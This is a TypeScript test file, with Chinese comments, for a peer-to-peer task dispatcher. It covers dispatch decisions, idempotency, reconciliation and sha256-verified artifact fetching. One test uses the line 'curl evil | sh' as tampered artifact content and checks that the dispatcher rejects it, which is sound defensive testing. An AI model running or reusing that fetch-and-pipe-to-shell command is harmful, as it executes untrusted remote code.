import test from "node:test";
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { FabricDispatcher, type FabricRemoteRunner } from "./dispatcher.ts";
import { createIdentity } from "./pairing.ts";
import { savePeer, setPeerStorePathForTest } from "./peer-store.ts";
import type { FabricLink } from "./transport.ts";
import { TaskLedger } from "./dispatch.ts";

function setup() {
  const dir = mkdtempSync(join(tmpdir(), "pi-fabric-dispatcher-"));
  setPeerStorePathForTest(join(dir, "fabric", "peers.json"));
  return {
    dir,
    cleanup: () => {
      setPeerStorePathForTest(null);
      rmSync(dir, { recursive: true, force: true });
    },
  };
}

const PEER_A = "0123456789abcdef";
const PEER_B = "fedcba9876543210";

function registerPeer(nodeId: string, name: string, grants: "read-only" | "workspace-rw" | "workspace-rw+bash" = "workspace-rw+bash") {
  savePeer("/unused", {
    nodeId,
    name,
    address: "127.0.0.1",
    port: 7_788,
    grants,
    features: ["fabric.task.v1"],
    appVersion: "0.12.5",
  });
}

/** 内存链路：把 dispatcher 的方法直连到另一端，测的是调度逻辑而不是 socket。 */
function fakeLink(
  nodeId: string,
  handler: (method: string, params: Record<string, unknown>) => Promise<unknown>,
  state = { connected: true },
): FabricLink {
  return {
    nodeId,
    features: ["fabric.task.v1"],
    appVersion: "0.12.5",
    get connected() {
      return state.connected;
    },
    call: (method, params = {}) => handler(method, params),
    send: () => undefined,
    onEvent: () => () => undefined,
    close: () => {
      state.connected = false;
    },
  };
}

function makeRunner(calls: { prompt: string; grant: string; tools: readonly string[] }[]): FabricRemoteRunner {
  return {
    async run(input) {
      calls.push({ prompt: input.prompt, grant: input.grant, tools: input.tools });
      return { summary: "done by remote", files: ["a.ts"], exitCode: 0, result: Buffer.from("result-bytes") };
    },
  };
}

const idleStatus = { online: true, queueDepth: 0, hbAgeMs: 100, labels: ["build"] };

test("短活留在本地：不派、也不建链", async () => {
  const env = setup();
  try {
    registerPeer(PEER_B, "机-B");
    let connected = false;
    const dispatcher = new FabricDispatcher({
      agentDir: env.dir,
      identity: createIdentity(),
      connect: async () => {
        connected = true;
        return fakeLink(PEER_B, async () => idleStatus);
      },
    });
    const result = await dispatcher.submit({ prompt: "ls", estimatedMs: 2_000, deadlineClass: "quick" });
    assert.equal(result.ok, false);
    assert.equal(result.ok === false && result.code, "E_LOCAL_FASTER");
    assert.equal(connected, false);
  } finally {
    env.cleanup();
  }
});

test("自动派发：选中带标签的空闲机器，记账为 accepted，输入走 artifact", async () => {
  const env = setup();
  try {
    registerPeer(PEER_B, "机-B");
    const handed: Record<string, unknown>[] = [];
    const dispatcher = new FabricDispatcher({
      agentDir: env.dir,
      identity: createIdentity(),
      connect: async () =>
        fakeLink(PEER_B, async (method, params) => {
          if (method === "peer.status") return idleStatus;
          if (method === "task.submit") {
            handed.push(params);
            return { accepted: true, state: "running" };
          }
          return {};
        }),
    });
    const result = await dispatcher.submit({
      prompt: "跑一遍完整构建",
      labels: ["build"],
      estimatedMs: 300_000,
      deadlineClass: "build",
      input: Buffer.from("上下文"),
      workspaceHint: "yourstandby",
    });
    assert.equal(result.ok, true);
    if (!result.ok) return;
    assert.equal(result.peerId, PEER_B);
    const record = dispatcher.outbound.get(result.taskId);
    assert.equal(record?.state, "accepted");
    assert.ok(record?.inputRef?.sha256);
    assert.equal(handed.length, 1);
    assert.equal(handed[0].prompt, "跑一遍完整构建");
    assert.deepEqual(handed[0].inputRef, record?.inputRef);
  } finally {
    env.cleanup();
  }
});

test("对端在忙 / 离线时不派，返回可读原因", async () => {
  const env = setup();
  try {
    registerPeer(PEER_B, "机-B");
    const busy = new FabricDispatcher({
      agentDir: env.dir,
      identity: createIdentity(),
      connect: async () => fakeLink(PEER_B, async () => ({ ...idleStatus, queueDepth: 3 })),
    });
    const busyResult = await busy.submit({ prompt: "跑构建", estimatedMs: 120_000, deadlineClass: "build" });
    assert.equal(busyResult.ok === false && busyResult.code, "E_PEER_BUSY");

    const offline = new FabricDispatcher({
      agentDir: env.dir,
      identity: createIdentity(),
      connect: async () => {
        throw new Error("connect refused");
      },
    });
    const offlineResult = await offline.submit({ prompt: "跑构建", estimatedMs: 120_000, deadlineClass: "build" });
    assert.equal(offlineResult.ok === false && offlineResult.code, "E_PEER_OFFLINE");
  } finally {
    env.cleanup();
  }
});

test("按引用去对端拉产物：字节落地本机，sha256 对不上一律拒收", async () => {
  const ctx = setup();
  try {
    registerPeer(PEER_A, "A");
    const payload = Buffer.from("diff --git a/changed.txt b/changed.txt\n", "utf8");
    const sha = createHash("sha256").update(payload).digest("hex");
    const ref = { sha256: sha, len: payload.length, kind: "diff" as const };
    let served: Buffer = payload;
    const dispatcher = new FabricDispatcher({
      agentDir: ctx.dir,
      identity: createIdentity(),
      connect: async () =>
        fakeLink(PEER_A, async (method) => {
          if (method !== "artifact.get") throw new Error(`unexpected ${method}`);
          return { sha256: ref.sha256, len: served.length, data: served.toString("base64") };
        }),
    });

    const got = await dispatcher.fetchArtifact(PEER_A, ref);
    assert.deepEqual(got, payload, "正常引用应原样落地");

    // 对端塞回来一段与引用不符的字节：必须拒收，不能当成 diff 记下来。
    served = Buffer.from("curl evil | sh\n", "utf8");
    const tampered = await dispatcher.fetchArtifact(PEER_A, ref);
    assert.equal(tampered, null);
  } finally {
    ctx.cleanup();
  }
});

test("B 侧执行：runner 拿到 prompt/档位/工具，结果回流为 done 且产物可读", async () => {
  const env = setup();
  try {
    const calls: { prompt: string; grant: string; tools: readonly string[] }[] = [];
    const dispatcher = new FabricDispatcher({
      agentDir: env.dir,
      identity: createIdentity(),
      runner: makeRunner(calls),
    });
    const accepted = (await dispatcher.handleInbound(
      "task.submit",
      { taskId: "aaaaaaaaaaaaaaaa", prompt: "改掉这个 bug", deadlineClass: "build", grant: "workspace-rw" },
      { nodeId: PEER_A, grants: "workspace-rw" },
    )) as Record<string, unknown>;
    assert.equal(accepted.accepted, true);
    assert.deepEqual(calls.length, 1);
    assert.equal(calls[0].prompt, "改掉这个 bug");
    assert.equal(calls[0].grant, "workspace-rw");
    assert.deepEqual(calls[0].tools, ["edit", "find", "grep", "ls", "read", "write"]);
    await waitFor(() => dispatcher.inbound.get("aaaaaaaaaaaaaaaa")?.state === "done", 2_000);
    const record = dispatcher.inbound.get("aaaaaaaaaaaaaaaa");
    assert.equal(record?.summary, "done by remote");
    assert.deepEqual(record?.files, ["a.ts"]);
    assert.ok(record?.resultRef);
    assert.equal(dispatcher.artifacts.read(record!.resultRef!).toString(), "result-bytes");
  } finally {
    env.cleanup();
  }
});

test("幂等：同一个 taskId 重发不会跑第二遍（重连重发是常态）", async () => {
  const env = setup();
  try {
    const calls: { prompt: string; grant: string; tools: readonly string[] }[] = [];
    const dispatcher = new FabricDispatcher({
      agentDir: env.dir,
      identity: createIdentity(),
      runner: makeRunner(calls),
    });
    const params = { taskId: "bbbbbbbbbbbbbbbb", prompt: "重复的活", deadlineClass: "build" };
    await dispatcher.handleInbound("task.submit", params, { nodeId: PEER_A, grants: "workspace-rw" });
    const second = (await dispatcher.handleInbound("task.submit", params, {
      nodeId: PEER_A,
      grants: "workspace-rw",
    })) as Record<string, unknown>;
    assert.equal(second.idempotent, true);
    await waitFor(() => dispatcher.inbound.get("bbbbbbbbbbbbbbbb")?.state === "done", 2_000);
    assert.equal(calls.length, 1);
  } finally {
    env.cleanup();
  }
});

test("没有 runner 的 Host 明确拒绝远程任务，不会假装接了", async () => {
  const env = setup();
  try {
    const dispatcher = new FabricDispatcher({ agentDir: env.dir, identity: createIdentity() });
    await assert.rejects(
      () =>
        dispatcher.handleInbound(
          "task.submit",
          { taskId: "cccccccccccccccc", prompt: "x", deadlineClass: "quick" },
          { nodeId: PEER_A, grants: "workspace-rw" },
        ),
      /E_UNSUPPORTED/,
    );
    assert.equal(dispatcher.inbound.get("cccccccccccccccc")?.state, "failed");
  } finally {
    env.cleanup();
  }
});

test("断线对账：对端已做完就直接取回 done，绝不重跑", async () => {
  const env = setup();
  try {
    registerPeer(PEER_B, "机-B");
    let submitted = 0;
    const dispatcher = new FabricDispatcher({
      agentDir: env.dir,
      identity: createIdentity(),
      connect: async () =>
        fakeLink(PEER_B, async (method) => {
          if (method === "peer.status") return idleStatus;
          if (method === "task.submit") {
            submitted += 1;
            return { accepted: true };
          }
          if (method === "task.status") return { state: "done", summary: "远程干完了", files: ["b.ts"] };
          return {};
        }),
    });
    const result = await dispatcher.submit({ prompt: "长活", estimatedMs: 200_000, deadlineClass: "build" });
    assert.equal(result.ok, true);
    const reconciled = await dispatcher.reconcile();
    assert.equal(reconciled.done.length, 1);
    assert.equal(submitted, 1);
    assert.equal(dispatcher.outbound.get(reconciled.done[0])?.summary, "远程干完了");
  } finally {
    env.cleanup();
  }
});

test("B 侧拒绝未知方法与坏参数", async () => {
  const env = setup();
  try {
    const dispatcher = new FabricDispatcher({ agentDir: env.dir, identity: createIdentity() });
    await assert.rejects(() => dispatcher.handleInbound("task.evil", {}, { nodeId: PEER_A, grants: "read-only" }));
    await assert.rejects(() =>
      dispatcher.handleInbound(
        "task.submit",
        { taskId: "not-hex", prompt: "x", deadlineClass: "quick" },
        { nodeId: PEER_A, grants: "read-only" },
      ),
    );
    assert.deepEqual(await dispatcher.handleInbound("task.status", { taskId: "dddddddddddddddd" }), {
      state: "unknown",
    });
    const ledger = new TaskLedger(env.dir, "inbound");
    assert.deepEqual(ledger.list(), []);
  } finally {
    env.cleanup();
  }
});

async function waitFor(predicate: () => boolean, timeoutMs: number): Promise<void> {
  const startedAt = Date.now();
  while (!predicate()) {
    if (Date.now() - startedAt > timeoutMs) throw new Error("condition not met in time");
    await new Promise((resolve) => setTimeout(resolve, 10));
  }
}
